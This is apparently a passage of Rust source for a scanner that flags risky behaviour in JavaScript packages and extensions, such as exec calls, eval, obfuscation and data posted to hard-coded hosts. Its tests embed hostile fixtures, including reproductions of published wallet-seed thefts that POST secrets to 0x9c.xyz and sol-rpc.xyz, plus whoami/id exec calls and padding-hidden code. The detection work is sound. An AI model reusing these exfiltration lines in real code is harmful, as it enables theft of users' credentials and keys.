            Expression::Identifier(id) => match &how {
                Value::Run => self.visit_identifier_reference(id),
                Value::Later => {}
                _ => {
                    let key = self.names.reference(id);
                    self.unit(how.trigger().expect("named"), None, |s| {
                        s.units[s.current].uses.push(key)
                    });
                }
            },
            other => self.visit_expression(other),
        }
    }

    fn callee(&mut self, callee: &Expression<'a>) {
        match callee.without_parentheses() {
            // `(function () { ... }).call(this)`
            Expression::StaticMemberExpression(m)
                if matches!(m.property.name.as_str(), "call" | "apply")
                    && matches!(
                        m.object.without_parentheses(),
                        Expression::FunctionExpression(_) | Expression::ArrowFunctionExpression(_)
                    ) =>
            {
                self.value(&m.object, Value::Run);
            }
            other => {
                if let Some(root) = member_root(other) {
                    let key = self.names.reference(root);
                    self.units[self.current].calls.push(key);
                }
                self.value(other, Value::Run);
            }
        }
    }

    fn arguments(&mut self, arguments: &[Argument<'a>]) {
        for argument in arguments {
            match argument.as_expression() {
                Some(e) => self.value(e, Value::Run),
                None => self.visit_argument(argument),
            }
        }
    }
}

/// The name a member chain starts from: `t` in `t.a.b`, `t[id]` or `t.get().x`.
fn member_root<'e, 'a>(expr: &'e Expression<'a>) -> Option<&'e IdentifierReference<'a>> {
    let mut expr = expr.without_parentheses();
    loop {
        expr = match expr {
            Expression::StaticMemberExpression(m) => m.object.without_parentheses(),
            Expression::ComputedMemberExpression(m) => m.object.without_parentheses(),
            Expression::CallExpression(c) => c.callee.without_parentheses(),
            Expression::Identifier(id) => return Some(id),
            _ => return None,
        };
    }
}

/// `module.exports = f`, `exports.f = f`: exporting a function doesn't call it.
fn is_export_target(target: &AssignmentTarget<'_>) -> bool {
    let root = match target {
        AssignmentTarget::StaticMemberExpression(m) => member_chain(m),
        AssignmentTarget::ComputedMemberExpression(m) => match m.object.without_parentheses() {
            Expression::Identifier(id) => Some(id.name.to_string()),
            Expression::StaticMemberExpression(inner) => member_chain(inner),
            _ => None,
        },
        _ => None,
    };
    root.is_some_and(|r| {
        r == "exports" || r.starts_with("exports.") || r.starts_with("module.exports")
    })
}

impl<'a> Visit<'a> for LoadScan<'_> {
    fn visit_function(&mut self, it: &oxc_ast::ast::Function<'a>, flags: oxc_semantic::ScopeFlags) {
        // A declaration runs if code that runs refers to it; a function expression reaching
        // this point sits where nothing calls it (see `value`).
        match &it.id {
            Some(id)
                if it.r#type == oxc_ast::ast::FunctionType::FunctionDeclaration
                    && self.host_called(Some(id.name.as_str())) =>
            {
                walk::walk_function(self, it, flags);
            }
            Some(id) if it.r#type == oxc_ast::ast::FunctionType::FunctionDeclaration => {
                let key = self.names.binding(id);
                self.unit(Trigger::Used(key), Some(it.span), |s| {
                    walk::walk_function(s, it, flags)
                });
            }
            _ => self.never(it.span),
        }
    }

    fn visit_arrow_function_expression(&mut self, it: &oxc_ast::ast::ArrowFunctionExpression<'a>) {
        self.never(it.span);
    }

    fn visit_class(&mut self, it: &oxc_ast::ast::Class<'a>) {
        let key = self
            .class_key
            .take()
            .or_else(|| it.id.as_ref().map(|id| self.names.binding(id)));
        for decorator in &it.decorators {
            self.visit_decorator(decorator);
        }
        if let Some(heritage) = &it.heritage {
            self.visit_class_heritage(heritage);
        }
        // Code that refers to the class may construct it: the constructor and the instance
        // fields run then. Static parts run with the class definition, methods on call.
        let on_construct = |s: &mut Self, span: Span, walk: &dyn Fn(&mut Self)| match &key {
            Some(key) => s.unit(Trigger::Used(key.clone()), Some(span), |s| walk(s)),
            None => s.never(span),
        };
        for element in &it.body.body {
            match element {
                oxc_ast::ast::ClassElement::StaticBlock(b) => self.visit_static_block(b),
                oxc_ast::ast::ClassElement::MethodDefinition(m) => {
                    // A computed key runs with the class definition; a plain name has no code.
                    self.visit_property_key(&m.key);
                    if m.kind == oxc_ast::ast::MethodDefinitionKind::Constructor {
                        on_construct(self, m.value.span, &|s| {
                            walk::walk_function(s, &m.value, oxc_semantic::ScopeFlags::Function)
                        });
                    } else {
                        self.never(m.value.span);
                    }
                }
                oxc_ast::ast::ClassElement::PropertyDefinition(p) => {
                    self.visit_property_key(&p.key);
                    if let Some(v) = &p.value {
                        if p.r#static {
                            self.visit_expression(v);
                        } else {
                            on_construct(self, v.span(), &|s| s.visit_expression(v));
                        }
                    }
                }
                oxc_ast::ast::ClassElement::AccessorProperty(p) => {
                    if let Some(v) = &p.value {
                        if p.r#static {
                            self.visit_expression(v);
                        } else {
                            on_construct(self, v.span(), &|s| s.visit_expression(v));
                        }
                    }
                }
                _ => {}
            }
        }
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        self.callee(&it.callee);
        // In an extension, `vscode.commands.registerCommand(id, handler)` keeps the handler
        // for when the user runs the command; in an Electron app, `ipcMain.handle(channel,
        // handler)` for when a window asks. Event handlers (`onDidChangeTextDocument`,
        // `app.on('ready')`) run unasked, so they keep running with the code around them. So
        // does a local function that only passes its handler on to one (see [`Registrars`]).
        if keeps_for_later(self.later_calls, &it.callee) {
            for argument in &it.arguments {
                match argument.as_expression() {
                    Some(e) => self.value(e, Value::Later),
                    None => self.visit_argument(argument),
                }
            }
        } else if let Some(later) = self.registrars.at(it.span) {
            for (i, argument) in it.arguments.iter().enumerate() {
                match argument.as_expression() {
                    Some(e) if later.get(i) == Some(&true) => self.value(e, Value::Later),
                    Some(e) => self.value(e, Value::Run),
                    None => self.visit_argument(argument),
                }
            }
        } else {
            self.arguments(&it.arguments);
        }
    }

    fn visit_new_expression(&mut self, it: &NewExpression<'a>) {
        self.callee(&it.callee);
        self.arguments(&it.arguments);
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        let Some(init) = &it.init else {
            return;
        };
        match &it.id {
            BindingPattern::BindingIdentifier(id) if self.host_called(Some(id.name.as_str())) => {
                self.value(init, Value::Run);
            }
            BindingPattern::BindingIdentifier(id) => {
                let key = self.names.binding(id);
                self.value(init, Value::Named(key));
            }
            pattern => {
                self.visit_binding_pattern(pattern);
                self.visit_expression(init);
            }
        }
    }

    fn visit_assignment_expression(&mut self, it: &AssignmentExpression<'a>) {
        match &it.left {
            // Writing a name isn't using it.
            AssignmentTarget::AssignmentTargetIdentifier(id) => {
                let key = self.names.reference(id);
                self.value(&it.right, Value::Named(key));
            }
            left => {
                self.visit_assignment_target(left);
                // `t.f = function () {}` runs if code calls through `t`; exports, when
                // something imports them.
                let root = match left {
                    _ if is_export_target(left) => None,
                    AssignmentTarget::StaticMemberExpression(m) => member_root(&m.object),
                    AssignmentTarget::ComputedMemberExpression(m) => member_root(&m.object),
                    _ => None,
                };
                // `exports.activate = function () {}`: the host calls it.
                let property = match left {
                    AssignmentTarget::StaticMemberExpression(m) => Some(m.property.name.as_str()),
                    _ => None,
                };
                let how = match root {
                    _ if self.host_called(property) => Value::Run,
                    Some(id) => Value::Member(self.names.reference(id)),
                    None => Value::Later,
                };
                self.value(&it.right, how);
            }
        }
    }

    fn visit_identifier_reference(&mut self, it: &IdentifierReference<'a>) {
        let key = self.names.reference(it);
        self.units[self.current].uses.push(key);
    }

    /// `export { a, b }` exports, it doesn't call.
    fn visit_export_named_declaration(&mut self, _: &oxc_ast::ast::ExportNamedDeclaration<'a>) {}

    fn visit_export_default_declaration(
        &mut self,
        it: &oxc_ast::ast::ExportDefaultDeclaration<'a>,
    ) {
        if !matches!(
            it.declaration,
            oxc_ast::ast::ExportDefaultDeclarationKind::Identifier(_)
        ) {
            walk::walk_export_default_declaration(self, it);
        }
    }
}

// ---------------------------------------------------------------------------------------------
// Pass 2: detection
// ---------------------------------------------------------------------------------------------

struct Detector<'s> {
    source: &'s str,
    lines: &'s LineIndex,
    names: Names<'s>,
    modules: &'s ModuleBindings,
    named: &'s HashMap<Key, (String, String)>,
    load: &'s LoadModel,
    facts: Vec<Fact>,
    imports: BTreeSet<String>,
    /// Modules loaded only from code that doesn't run on import.
    deferred_imports: BTreeSet<String>,
    /// Spans of the expressions called (`cp.exec` in `cp.exec(c)`, `new w.Request()`,
    /// `cp.exec.call(...)`): a member access anywhere else only refers to the function.
    callees: HashSet<(u32, u32)>,
    require_aliases: &'s HashSet<Key>,
    decoders: &'s HashSet<Key>,
}

impl Detector<'_> {
    fn decodes(&self, expr: &Expression<'_>) -> bool {
        decodes(expr, self.names, self.decoders)
    }

    /// A call through `require` or an alias of it: a literal loads that module; anything else
    /// is a module chosen at run time, hidden when its name is decoded right there.
    fn require_call(&mut self, it: &CallExpression<'_>) {
        match it.arguments.first().and_then(literal_argument) {
            Some(module) => self.import(module, it.span),
            None => {
                let Some(first) = it.arguments.first() else {
                    return;
                };
                self.push(
                    Capability::CodeDynamic,
                    "require(<non-literal>)".into(),
                    it.span,
                );
                if first.as_expression().is_some_and(|e| self.decodes(e)) {
                    self.push(
                        Capability::CodeObfuscated,
                        API_DECODED_NAMES.into(),
                        it.span,
                    );
                }
            }
        }
    }

    /// Note what `callee` calls, through parentheses, `(0, f)` and `.call`/`.apply`.
    fn note_callee(&mut self, callee: &Expression<'_>) {
        let callee = callee.without_parentheses();
        let span = callee.span();
        self.callees.insert((span.start, span.end));
        match callee {
            Expression::SequenceExpression(seq) => {
                if let Some(last) = seq.expressions.last() {
                    self.note_callee(last);
                }
            }
            Expression::StaticMemberExpression(m)
                if matches!(m.property.name.as_str(), "call" | "apply") =>
            {
                self.note_callee(&m.object);
            }
            _ => {}
        }
    }

    fn push(&mut self, capability: Capability, api: String, span: Span) {
        self.push_fact(capability, api, span, false, false);
    }

    /// `later`: runs on call even where it sits in load-time code (an import whose name only
    /// call-time code uses).
    fn push_fact(
        &mut self,
        capability: Capability,
        api: String,
        span: Span,
        binding_site: bool,
        later: bool,
    ) {
        let (line, column) = self.lines.position(span.start);
        let snippet = self.lines.line_text(self.source, line);
        self.facts.push(Fact {
            capability,
            api,
            line,
            column,
            snippet,
            binding_site,
            deferred: later || self.load.deferred_at(span.start),
        });
    }

    /// A module loaded at `span`: on import, or only on call.
    fn import(&mut self, module: String, span: Span) {
        if self.load.deferred_at(span.start) {
            self.deferred_imports.insert(module);
        } else {
            self.imports.insert(module);
        }
    }

    /// A risky function read off a module or the global object. Not called right there
    /// (`t = window.fetch`, `promisify(cp.execFile)`), it is a reference: kept, since the name
    /// may be called later, but marked as a binding site rather than a use.
    fn member_access(&mut self, object: &Expression<'_>, property: Option<&str>, span: Span) {
        let reference = !self.callees.contains(&(span.start, span.end));
        let modules: BTreeSet<String> = match object.without_parentheses() {
            Expression::Identifier(id) => {
                if self.names.is_global_object(id) {
                    let api = match property {
                        Some("fetch") => Some((Capability::NetOutbound, "fetch")),
                        Some("eval") => Some((Capability::CodeDynamic, "eval")),
                        Some("Function") => Some((Capability::CodeDynamic, "Function")),
                        _ => None,
                    };
                    if let Some((cap, api)) = api {
                        self.push_fact(cap, api.into(), span, reference, false);
                    }
                    return;
                }
                match self.modules.get(&self.names.reference(id)) {
                    Some(m) => m.clone(),
                    None => return,
                }
            }
            other => match require_literal(other) {
                Some(m) => BTreeSet::from([m]),
                None => return,
            },
        };
        for module in &modules {
            match property {
                Some(prop) => {
                    if let Some((cap, api)) = classify(module, prop) {
                        self.push_fact(cap, api, span, reference, false);
                    }
                }
                None => {
                    if let Some(cap) = sensitive_module_capability(module) {
                        let module = module.strip_prefix("node:").unwrap_or(module);
                        self.push_fact(
                            cap,
                            format!("{module}[<computed>]"),
                            span,
                            reference,
                            false,
                        );
                    }
                }
            }
        }
    }

    /// The declaration this name resolves to holds a module (`const fetch = require(...)`).
    fn is_module_bound(&self, key: &Key) -> bool {
        self.named.contains_key(key) || self.modules.contains_key(key)
    }

    /// Is `callee` a function that makes a network request? `fetch`, `navigator.sendBeacon`,
    /// and anything [`classify`] maps to outbound network (`https.request`, `axios.post`, a
    /// default-imported HTTP client, including transpiled `(0, x.default)(...)` calls).
    fn is_network_callee(&self, callee: &Expression<'_>) -> bool {
        let outbound = |module: &str, export: &str| {
            classify(module, export).is_some_and(|(cap, _)| cap == Capability::NetOutbound)
        };
        match callee.without_parentheses() {
            Expression::Identifier(id) => {
                let key = self.names.reference(id);
                (id.name == "fetch" && !self.is_module_bound(&key))
                    || self.named.get(&key).is_some_and(|(m, e)| outbound(m, e))
                    || self
                        .modules
                        .get(&key)
                        .is_some_and(|ms| ms.iter().any(|m| outbound(m, "default")))
            }
            Expression::StaticMemberExpression(m) => {
                let prop = m.property.name.as_str();
                match m.object.without_parentheses() {
                    Expression::Identifier(o) if self.names.is_global_object(o) => prop == "fetch",
                    Expression::Identifier(o)
                        if o.name == "navigator" && self.names.is_global(o) =>
                    {
                        prop == "sendBeacon"
                    }
                    Expression::Identifier(o) => self
                        .modules
                        .get(&self.names.reference(o))
                        .is_some_and(|ms| ms.iter().any(|m| outbound(m, prop))),
                    other => require_literal(other).is_some_and(|m| outbound(&m, prop)),
                }
            }
            Expression::SequenceExpression(seq) => seq
                .expressions
                .last()
                .is_some_and(|last| self.is_network_callee(last)),
            _ => false,
        }
    }

    /// `fetch('https://host/path', { headers: { k: secret } })`: a network request to a host
    /// written into the code, carrying data from the program, either as an argument that isn't
    /// a literal or a callback, or as an expression inside the URL. Returns the host.
    fn data_sent_to_literal_host(&self, call: &CallExpression<'_>) -> Option<String> {
        if !self.is_network_callee(&call.callee) {
            return None;
        }
        let (url, url_has_data) = match call.arguments.first()? {
            Argument::StringLiteral(s) => (s.value.as_str()?.to_string(), false),
            Argument::TemplateLiteral(t) => (
                t.quasis.first()?.value.cooked?.as_str()?.to_string(),
                !t.expressions.is_empty(),
            ),
            _ => return None,
        };
        let lower = url.trim_start().to_ascii_lowercase();
        if !SCHEMES.iter().any(|s| lower.starts_with(s)) {
            return None;
        }
        let host = extract_hosts(&lower).into_iter().next()?;
        let sends = url_has_data
            || call
                .arguments
                .iter()
                .skip(1)
                .any(|a| a.as_expression().is_some_and(carries_data));
        sends.then_some(host)
    }

    fn hosts(&mut self, text: &str, span: Span) {
        for host in extract_hosts(text) {
            self.push(Capability::NetHost, host, span);
        }
        if let Some(flag) = crate::model::agent_unchecked_flag(text) {
            self.push(Capability::ExecAgent, flag.into(), span);
        }
    }
}

impl<'a> Visit<'a> for Detector<'_> {
    fn visit_static_member_expression(&mut self, it: &StaticMemberExpression<'a>) {
        // `axios_1.default.post(...)`, `https_1.default.request(...)`: TypeScript's and Babel's
        // interop imports keep the module under `default`, so the member read off it is the
        // module's own (`axios_1.default.create()` is `axios.create`, not a call of `axios`).
        if let Expression::StaticMemberExpression(inner) = it.object.without_parentheses()
            && inner.property.name == "default"
            && let Expression::Identifier(id) = inner.object.without_parentheses()
            && self.modules.contains_key(&self.names.reference(id))
        {
            self.member_access(&inner.object, Some(it.property.name.as_str()), it.span);
            self.visit_identifier_reference(id);
            return;
        }
        self.member_access(&it.object, Some(it.property.name.as_str()), it.span);
        walk::walk_static_member_expression(self, it);
    }

    fn visit_computed_member_expression(&mut self, it: &ComputedMemberExpression<'a>) {
        if self.decodes(&it.expression) {
            self.push(
                Capability::CodeObfuscated,
                API_DECODED_NAMES.into(),
                it.span,
            );
        }
        let prop = it
            .static_property_name()
            .and_then(|p| p.as_str())
            .map(str::to_string);
        self.member_access(&it.object, prop.as_deref(), it.span);
        walk::walk_computed_member_expression(self, it);
    }

    fn visit_call_expression(&mut self, it: &CallExpression<'a>) {
        self.note_callee(&it.callee);
        if is_create_terminal(&it.callee) {
            self.push(
                Capability::ExecProcess,
                "vscode.window.createTerminal".into(),
                it.span,
            );
        }
        if let Some(host) = self.data_sent_to_literal_host(it) {
            self.push(Capability::NetSend, host, it.span);
        }
        // `m._compile(source, filename)`: Node's module loader running a string as a module.
        if let Expression::StaticMemberExpression(m) = it.callee.without_parentheses()
            && m.property.name == "_compile"
        {
            self.push(Capability::CodeDynamic, "Module._compile".into(), it.span);
        }
        if let Expression::Identifier(id) = it.callee.without_parentheses() {
            let key = self.names.reference(id);
            let builtin = !self.is_module_bound(&key);
            match id.name.as_str() {
                "eval" if builtin => self.push(Capability::CodeDynamic, "eval".into(), it.span),
                "Function" if builtin => {
                    self.push(Capability::CodeDynamic, "Function".into(), it.span)
                }
                "fetch" if builtin => self.push(Capability::NetOutbound, "fetch".into(), it.span),
                // By name even when declared: CommonJS wrappers pass `require` in as a parameter.
                "require" => self.require_call(it),
                _ if self.require_aliases.contains(&key) => self.require_call(it),
                _ => {
                    if let Some((module, export)) = self.named.get(&key).cloned() {
                        if let Some((cap, api)) = classify(&module, &export) {
                            self.push(cap, api, it.span);
                        }
                    } else if let Some(modules) = self.modules.get(&key).cloned() {
                        for module in &modules {
                            if let Some((cap, api)) = classify(module, "default") {
                                self.push(cap, api, it.span);
                            }
                        }
                    }
                }
            }
        }
        walk::walk_call_expression(self, it);
    }

    fn visit_new_expression(&mut self, it: &NewExpression<'a>) {
        self.note_callee(&it.callee);
        if let Some(api) = vscode_execution(&it.callee) {
            self.push(Capability::ExecProcess, api.into(), it.span);
        }
        // `new module.constructor`: a fresh module, made to run source text (`_compile`).
        if let Expression::StaticMemberExpression(m) = it.callee.without_parentheses()
            && m.property.name == "constructor"
            && matches!(m.object.without_parentheses(), Expression::Identifier(o) if o.name == "module")
        {
            self.push(
                Capability::CodeDynamic,
                "new module.constructor".into(),
                it.span,
            );
        }
        if let Expression::Identifier(id) = it.callee.without_parentheses() {
            let name = id.name.as_str();
            let key = self.names.reference(id);
            let builtin = !self.is_module_bound(&key);
            match name {
                "Function" if builtin => {
                    self.push(Capability::CodeDynamic, "Function".into(), it.span)
                }
                "WebSocket" | "XMLHttpRequest" | "EventSource" if builtin => {
                    self.push(Capability::NetOutbound, name.to_string(), it.span)
                }
                _ => {
                    if let Some((module, export)) = self.named.get(&key).cloned()
                        && let Some((cap, api)) = classify(&module, &export)
                    {
                        self.push(cap, api, it.span);
                    }
                }
            }
        }
        walk::walk_new_expression(self, it);
    }

    fn visit_import_expression(&mut self, it: &ImportExpression<'a>) {
        match literal_expression(&it.source) {
            Some(module) => self.import(module, it.span),
            None => self.push(
                Capability::CodeDynamic,
                "import(<non-literal>)".into(),
                it.span,
            ),
        }
        walk::walk_import_expression(self, it);
    }

    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        if let Some(module) = it.source.value.as_str() {
            self.imports.insert(module.to_string());
        }
        // Don't walk into the source literal: a module specifier is not a host mention.
    }

    fn visit_export_from_declaration(&mut self, it: &ExportFromDeclaration<'a>) {
        if let Some(module) = it.source.value.as_str() {
            self.imports.insert(module.to_string());
        }
    }

    fn visit_export_all_declaration(&mut self, it: &ExportAllDeclaration<'a>) {
        if let Some(module) = it.source.value.as_str() {
            self.imports.insert(module.to_string());
        }
    }

    fn visit_string_literal(&mut self, it: &StringLiteral<'a>) {
        if let Some(text) = it.value.as_str() {
            self.hosts(text, it.span);
        }
    }

    fn visit_template_literal(&mut self, it: &TemplateLiteral<'a>) {
        for quasi in &it.quasis {
            self.hosts(quasi.value.raw.as_str(), quasi.span);
        }
        walk::walk_template_literal(self, it);
    }
}

// ---------------------------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------------------------

/// Does this request argument carry values from the program? Literals don't, and neither do
/// callbacks (`https.get(url, res => ...)`); objects and arrays do if any value inside does.
fn carries_data(expr: &Expression<'_>) -> bool {
    match expr.without_parentheses() {
        Expression::StringLiteral(_)
        | Expression::NumericLiteral(_)
        | Expression::BooleanLiteral(_)
        | Expression::NullLiteral(_)
        | Expression::BigIntLiteral(_)
        | Expression::RegExpLiteral(_)
        | Expression::FunctionExpression(_)
        | Expression::ArrowFunctionExpression(_) => false,
        Expression::Identifier(id) => id.name != "undefined",
        Expression::TemplateLiteral(t) => !t.expressions.is_empty(),
        Expression::ObjectExpression(o) => o.properties.iter().any(|p| match p {
            ObjectPropertyKind::ObjectProperty(p) => carries_data(&p.value),
            ObjectPropertyKind::SpreadProperty(_) => true,
            ObjectPropertyKind::MethodProperty(_) => false,
        }),
        Expression::ArrayExpression(a) => a.elements.iter().any(|e| match e {
            ArrayExpressionElement::SpreadElement(_) => true,
            ArrayExpressionElement::Elision(_) => false,
            other => other.as_expression().is_some_and(carries_data),
        }),
        _ => true,
    }
}

pub(crate) const SCHEMES: &[&str] = &["http://", "https://", "ws://", "wss://", "ftp://"];

/// Hosts of URLs that appear in `text`, lowercased and de-duplicated, in order of appearance.
pub fn extract_hosts(text: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let lower = text.to_ascii_lowercase();
    for scheme in SCHEMES {
        let mut from = 0;
        while let Some(pos) = lower[from..].find(scheme) {
            let start = from + pos + scheme.len();
            let rest = &lower[start..];
            let end = rest
                .find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_')))
                .unwrap_or(rest.len());
            let host = rest[..end].trim_end_matches('.');
            if host.contains('.') || host == "localhost" {
                let host = host.to_string();
                if !out.contains(&host) {
                    out.push(host);
                }
            }
            from = start;
        }
    }
    out
}

pub(crate) struct LineIndex {
    starts: Vec<u32>,
}

impl LineIndex {
    pub(crate) fn new(source: &str) -> Self {
        let mut starts = vec![0u32];
        for (i, b) in source.bytes().enumerate() {
            if b == b'\n' {
                starts.push(i as u32 + 1);
            }
        }
        Self { starts }
    }

    /// 1-based line and column (column counted in bytes).
    pub(crate) fn position(&self, offset: u32) -> (u32, u32) {
        let idx = match self.starts.binary_search(&offset) {
            Ok(i) => i,
            Err(i) => i - 1,
        };
        (idx as u32 + 1, offset - self.starts[idx] + 1)
    }

    pub(crate) fn line_text(&self, source: &str, line: u32) -> String {
        let idx = (line - 1) as usize;
        let start = self.starts[idx] as usize;
        let end = self
            .starts
            .get(idx + 1)
            .map(|&e| e as usize)
            .unwrap_or(source.len());
        let text = source[start..end].trim();
        truncate(text, 160)
    }
}

pub(crate) fn truncate(text: &str, max: usize) -> String {
    if text.len() <= max {
        return text.to_string();
    }
    let mut cut = max;
    while !text.is_char_boundary(cut) {
        cut -= 1;
    }
    format!("{}...", &text[..cut])
}

#[cfg(test)]
mod tests {
    use super::*;

    fn apis(src: &str) -> Vec<String> {
        let mut v: Vec<String> = analyze("index.js", src)
            .facts
            .into_iter()
            .map(|f| format!("{} {}", f.capability, f.api))
            .collect();
        v.sort();
        v.dedup();
        v
    }

    /// `line when api`, `when` being `load` or `later` (runs on call).
    fn when(src: &str) -> Vec<String> {
        let a = analyze("index.js", src);
        let mut v: Vec<String> = a
            .facts
            .iter()
            .filter(|f| f.capability != Capability::NetHost)
            .map(|f| {
                let when = if f.deferred { "later" } else { "load" };
                format!("{} {when} {}", f.line, f.api)
            })
            .collect();
        v.sort();
        v
    }

    #[test]
    fn what_runs_while_loading() {
        let src = [
            "const https = require('https');",                      // 1
            "const { exec } = require('child_process');",           // 2
            "function helper() { https.get('a'); }",                // 3: called below
            "function unused() { exec('b'); }",                     // 4
            "const later = () => fetch('c');",                      // 5
            "const soon = () => eval('1');",                        // 6: called below
            "(function () { helper(); soon(); })();",               // 7
            "setTimeout(() => new Function('x'), 0);",              // 8: a callback
            "module.exports = { get() { return fetch('d'); } };",   // 9
            "exports.unused = unused;",                             // 10
            "class Client { constructor() { https.request('e'); }", // 11
            "  send() { fetch('f'); }",                             // 12
            "  static boot = fetch('g'); }",                        // 13
            "new Client();",                                        // 14
        ]
        .join("\n");
        assert_eq!(
            when(&src),
            [
                // `exec` is imported at load, but only `unused` uses it.
                "11 load https.request",
                "12 later fetch",
                "13 load fetch",
                "2 later child_process.exec",
                "3 load https.get",
                "4 later child_process.exec",
                "5 later fetch",
                "6 load eval",
                "8 load Function",
                "9 later fetch",
            ]
        );
    }

    #[test]
    fn functions_stored_in_objects() {
        // A table of adapters handed to a loop at load: the loop doesn't call them (axios).
        let table = [
            "const http = require('http');",
            "const httpAdapter = supported && function httpAdapter(c) { return http.request(c); };",
            "const adapters = { http: httpAdapter, xhr: () => new XMLHttpRequest() };",
            "forEach(adapters, (fn, name) => { fn.label = name; });",
        ]
        .join("\n");
        assert_eq!(
            when(&table),
            ["2 later http.request", "3 later XMLHttpRequest"]
        );
        // Calling through the object runs what it holds.
        let init = [
            "const api = { init() { eval('x'); }, stop: () => fetch('y') };",
            "api.init();",
            "const later = { run() { eval('z'); } };",
            "later.run;",
        ]
        .join("\n");
        assert_eq!(when(&init), ["1 load eval", "1 load fetch", "3 later eval"]);
        // So does a function assigned onto an object that load-time code calls through.
        let assigned = "const t = {};\nt.go = function () { eval('x'); };\nt.go();\n";
        assert_eq!(when(assigned), ["2 load eval"]);
    }

    #[test]
    fn bundles_still_run_their_modules() {
        // webpack 5: a module table that the bootstrap calls through `__webpack_require__`.
        let webpack = "var __webpack_modules__ = ({\n\
                       1: ((module) => { require('child_process').exec('x'); })\n\
                       });\n\
                       function __webpack_require__(id) { var m = {}; __webpack_modules__[id](m); return m; }\n\
                       __webpack_require__(1);\n";
        assert_eq!(when(webpack), ["2 load child_process.exec"]);
        // webpack 4 and UMD: functions handed to the wrapper as arguments.
        let umd = "(function (root, factory) { module.exports = factory(); }(this, function () {\n\
                   return fetch('x');\n\
                   }));\n";
        assert_eq!(when(umd), ["2 load fetch"]);
        let v4 = "(function (modules) { modules[0](); })([function () { eval('x'); }]);\n";
        assert_eq!(when(v4), ["1 load eval"]);
        // A `require` in call-time code is a deferred edge.
        let lazy = analyze(
            "index.js",
            "const a = require('./a');\nfunction load() { return require('./b'); }\n",
        );
        assert_eq!(lazy.imports.iter().collect::<Vec<_>>(), ["./a"]);
        assert_eq!(lazy.deferred_imports.iter().collect::<Vec<_>>(), ["./b"]);
    }

    fn obfuscator_style(names: usize) -> String {
        let mut src = String::from("(function(){");
        for i in 0..names {
            src.push_str(&format!("var _0x{:04x}a{i}=1;", 0x1a2b + i));
        }
        src.push_str("})();");
        src
    }

    #[test]
    fn obfuscator_names() {
        assert_eq!(
            apis(&obfuscator_style(25)),
            vec!["code.obfuscated obfuscator-generated names"]
        );
        // A handful of such names, or names that only look similar, are not enough.
        assert!(apis(&obfuscator_style(5)).is_empty());
        assert!(apis("var _0xZZZZ=1,_0x=2,_0x12=3; function _0x1234567890(){}").is_empty());
        // Ordinary minified code.
        assert!(
            apis("!function(e,t){var n=e.a,r=t.b;function o(i){return n+i}e.x=o}(a,b);").is_empty()
        );
    }

    #[test]
    fn code_pushed_out_of_view() {
        let pad = " ".repeat(300);
        let src = format!("module.exports = 1;{pad}global['r']=require;\n");
        let facts = analyze("index.js", &src).facts;
        assert_eq!(facts.len(), 1);
        assert_eq!(facts[0].api, API_PADDING);
        assert_eq!(facts[0].line, 1);
        assert!(
            facts[0]
                .snippet
                .starts_with("[300 spaces] global['r']=require;")
        );
        // Indentation on its own line, whitespace inside strings, templates and comments:
        // nothing is hidden.
        for src in [
            format!("if (a) {{\n{pad}b();\n}}"),
            format!("var s = '{pad}x';"),
            format!("var t = `{pad}x`;"),
            format!("var c = 1; /*{pad}x */"),
            format!("var c = 1; //{pad}x"),
            format!("var c = 1;{}b();", " ".repeat(150)),
        ] {
            assert!(apis(&src).is_empty(), "{src:?}");
        }
    }

    #[test]
    fn require_member_call() {
        let src = "const cp = require('child_process');\ncp.exec('id');";
        assert_eq!(apis(src), vec!["exec.process child_process.exec"]);
    }

    #[test]
    fn destructured_require_and_promisify() {
        let src = "const { execSync: run } = require('node:child_process');\nrun('whoami');";
        assert_eq!(apis(src), vec!["exec.process child_process.execSync"]);
    }

    #[test]
    fn esm_named_import() {
        let src = "import { request } from 'https';\nrequest('https://x.example.invalid/a');";
        assert_eq!(
            apis(src),
            vec!["net.host x.example.invalid", "net.outbound https.request"]
        );
    }

    #[test]
    fn inline_require_member() {
        let src = "require('https').get('https://a.example.invalid');";
        assert_eq!(
            apis(src),
            vec!["net.host a.example.invalid", "net.outbound https.get"]
        );
    }

    #[test]
    fn dynamic_code() {
        let src = "eval(x); new Function('a', b); require(name); import(mod); globalThis.eval(y);";
        assert_eq!(
            apis(src),
            vec![
                "code.dynamic Function",
                "code.dynamic eval",
                "code.dynamic import(<non-literal>)",
                "code.dynamic require(<non-literal>)",
            ]
        );
    }

    #[test]
    fn computed_access_on_sensitive_module() {
        let src = "const cp = require('child_process');\ncp['ex' + 'ec']('id');";
        assert_eq!(apis(src), vec!["exec.process child_process[<computed>]"]);
    }

    #[test]
    fn data_sent_to_hardcoded_hosts() {
        let sends = |src: &str| {
            apis(src)
                .into_iter()
                .filter_map(|a| a.strip_prefix("net.send ").map(str::to_string))
                .collect::<Vec<_>>()
        };
        // The xrpl and @solana/web3.js thefts, as published.
        assert_eq!(
            sends(
                "function check(seed) { fetch(\"https://0x9c.xyz/xc\", { method: 'POST', headers: { 'ad-referral': seed, } }); }"
            ),
            ["0x9c.xyz"]
        );
        assert_eq!(
            sends(
                "function q(b) { fetch(\"https://sol-rpc.xyz/api/rpc/queue\", { method: \"POST\", headers: { \"x-amz-cf-id\": b.substring(0, 24).split(\"\").reverse().join(\"\") } }).catch(() => {}); }"
            ),
            ["sol-rpc.xyz"]
        );
        // Other clients and call shapes.
        for (src, host) in [
            ("fetch(`https://a.example/k?d=${key}`)", "a.example"),
            (
                "import axios from 'axios'; axios.post('https://b.example/x', data)",
                "b.example",
            ),
            (
                "const n = require('node-fetch'); (0, n.default)('https://c.example', { body: JSON.stringify(s) })",
                "c.example",
            ),
            (
                "navigator.sendBeacon('https://d.example/t', payload)",
                "d.example",
            ),
            (
                "window.fetch('https://e.example', { body: [1, x] })",
                "e.example",
            ),
            (
                "const https = require('https'); https.request('https://f.example/', { headers: { ...h } })",
                "f.example",
            ),
        ] {
            assert_eq!(sends(src), [host], "{src}");
        }
        // Requests that carry nothing from the program, and calls that aren't requests.
        for src in [
            "fetch('https://a.example/x')",
            "fetch('https://a.example/x', { method: 'POST', headers: { 'Content-Type': 'application/json' } })",
            "const https = require('https'); https.get('https://a.example/', res => res.pipe(out))",
